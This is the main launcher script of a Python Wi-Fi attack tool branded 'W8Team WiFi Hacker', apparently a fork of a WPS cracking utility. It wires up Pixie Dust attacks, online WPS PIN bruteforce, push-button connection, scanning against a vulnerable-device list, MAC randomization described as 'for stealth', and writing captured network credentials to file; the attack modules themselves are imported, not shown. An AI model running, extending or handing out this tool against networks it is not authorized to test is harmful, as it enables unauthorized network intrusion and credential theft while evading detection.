#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
W8Team WiFi Hacker - Advanced Auto System
"""
import sys
import os
import argparse
from pathlib import Path

from src.ui import MenuHandler, EnhancedReporter, show_w8team_banner
from src.attacker import Companion
from src.scanner import WiFiScanner
from src.utils import die, iface_up, randomize_mac

if __name__ == '__main__':
    # Check if running with menu system (no arguments)
    if len(sys.argv) == 1:
        # Run interactive menu system
        if sys.hexversion < 0x03060F0:
            die("The program requires Python 3.6 and above")
        if os.getuid() != 0:
            die("Run it as root")

        # Start menu system
        MENU_HANDLER = MenuHandler()
        MENU_HANDLER.run_menu()
        sys.exit(0)

    PARSER = argparse.ArgumentParser(
        description='W8Team WiFi Hacker - Advanced Auto System v2.0',
        epilog='Example: %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K'
        )

    PARSER.add_argument(
        '-i', '--interface',
        type=str,
        required=True,
        help='Name of the interface to use'
        )
    PARSER.add_argument(
        '-b', '--bssid',
        type=str,
        help='BSSID of the target AP'
        )
    PARSER.add_argument(
        '-p', '--pin',
        type=str,
        help='Use the specified pin (arbitrary string or 4/8 digit pin)'
        )
    PARSER.add_argument(
        '-K', '--pixie-dust',
        action='store_true',
        help='Run Pixie Dust attack'
        )
    PARSER.add_argument(
        '-F', '--pixie-force',
        action='store_true',
        help='Run Pixiewps with --force option (bruteforce full range)'
        )
    PARSER.add_argument(
        '-X', '--show-pixie-cmd',
        action='store_true',
        help='Always print Pixiewps command'
        )
    PARSER.add_argument(
        '-B', '--bruteforce',
        action='store_true',
        help='Run online bruteforce attack'
        )
    PARSER.add_argument(
        '--pbc', '--push-button-connect',
        action='store_true',
        help='Run WPS push button connection'
        )
    PARSER.add_argument(
        '-d', '--delay',
        type=float,
        help='Set the delay between pin attempts'
        )
    PARSER.add_argument(
        '-w', '--write',
        action='store_true',
        help='Write credentials to the file on success'
        )
    PARSER.add_argument(
        '--iface-down',
        action='store_true',
        help='Down network interface when the work is finished'
        )
    PARSER.add_argument(
        '--vuln-list',
        type=str,
        default=os.path.dirname(os.path.realpath(__file__)) + '/vulnwsc.txt',
        help='Use custom file with vulnerable devices list'
    )
    PARSER.add_argument(
        '-l', '--loop',
        action='store_true',
        help='Run in a loop'
    )
    PARSER.add_argument(
        '-r', '--reverse-scan',
        action='store_true',
        help='Reverse order of networks in the list of networks. Useful on small displays'
    )
    PARSER.add_argument(
        '--mtk-wifi',
        action='store_true',
        help='Activate MediaTek Wi-Fi interface driver on startup and deactivate it on exit '
             '(for internal Wi-Fi adapters implemented in MediaTek SoCs). '
             'Turn off Wi-Fi in the system settings before using this.'
    )
    PARSER.add_argument(
        '-v', '--verbose',
        action='store_true',
        help='Verbose output'
        )
    PARSER.add_argument(
        '--mac-rand',
        action='store_true',
        help='Randomize MAC address for stealth'
        )
    PARSER.add_argument(
        '--html-report',
        action='store_true',
        help='Generate HTML report after session'
        )
    PARSER.add_argument(
        '--json-export',
        action='store_true',
        help='Export session data as JSON'
        )
    PARSER.add_argument(
        '--threads',
        type=int,
        default=1,
        help='Number of threads for parallel attacks (experimental)'
        )

    ARGS = PARSER.parse_args()

    if sys.hexversion < 0x03060F0:
        die("The program requires Python 3.6 and above")
    if os.getuid() != 0:
        die("Run it as root")

    if ARGS.mtk_wifi:
        WMTWIFI_DEVICE = Path("/dev/wmtWifi")
        if not WMTWIFI_DEVICE.is_char_device():
            die("Unable to activate MediaTek Wi-Fi interface device (--mtk-wifi): "
                "/dev/wmtWifi does not exist or it is not a character device")
        WMTWIFI_DEVICE.chmod(0o644)
        WMTWIFI_DEVICE.write_text("1")

    if not iface_up(ARGS.interface):
        die(f'Unable to up interface "{ARGS.interface}"')

    # Initialize enhanced reporter
    REPORTER = None
    if ARGS.html_report or ARGS.json_export:
        REPORTS_DIR = os.path.dirname(os.path.realpath(__file__)) + '/reports/'
        REPORTER = EnhancedReporter(REPORTS_DIR)
        print(f'[*] Enhanced reporting enabled (Session ID: {REPORTER.session_data["session_id"]})')

    # MAC address randomization
    if ARGS.mac_rand:
        print('[*] Randomizing MAC address for stealth...')
        randomize_mac(ARGS.interface)

    show_w8team_banner()
    while True:
        try:
            show_w8team_banner()
            COMPANION = Companion(ARGS.interface, ARGS.write, print_debug=ARGS.verbose)
            if ARGS.pbc:
                COMPANION.single_connection(pbc_mode=True)
            else:
                if not ARGS.bssid:
                    try:
                        with open(ARGS.vuln_list, 'r', encoding='utf-8') as file:
                            VULN_LIST = file.read().splitlines()
                    except FileNotFoundError:
                        VULN_LIST = []
                    SCANNER = WiFiScanner(ARGS.interface, VULN_LIST,
                                          reverse_scan=ARGS.reverse_scan)
                    if not ARGS.loop:
                        print('[*] BSSID not specified (--bssid) — scanning for available networks')
                    ARGS.bssid = SCANNER.prompt_network()

                if ARGS.bssid:
                    COMPANION = Companion(ARGS.interface, ARGS.write, print_debug=ARGS.verbose)
                    if ARGS.bruteforce:
                        COMPANION.smart_bruteforce(ARGS.bssid, ARGS.pin, ARGS.delay)
                    else:
                        COMPANION.single_connection(ARGS.bssid, ARGS.pin, ARGS.pixie_dust,
                                                    ARGS.show_pixie_cmd, ARGS.pixie_force)
            if not ARGS.loop:
                break
            else:
                ARGS.bssid = None
        except KeyboardInterrupt:
            if ARGS.loop:
                if input("\n[?] Exit the script (otherwise continue to AP scan)? [N/y] ").lower() == 'y':
                    print("Aborting…")
                    break
                else:
                    ARGS.bssid = None
            else:
                print("\nAborting…")
                break

    # Generate reports if enabled
    if REPORTER and (ARGS.html_report or ARGS.json_export):
        print('\n[*] Generating reports...')
        if ARGS.html_report:
            HTML_FILE = REPORTER.generate_html_report()
            print(f'[+] HTML report saved: {HTML_FILE}')
        if ARGS.json_export:
            JSON_FILE = REPORTER.save_json_report()
            print(f'[+] JSON data exported: {JSON_FILE}')

    if ARGS.iface_down:
        iface_up(ARGS.interface, down=True)

    if ARGS.mtk_wifi:
        # pylint: disable=used-before-assignment
        WMTWIFI_DEVICE.write_text("0")
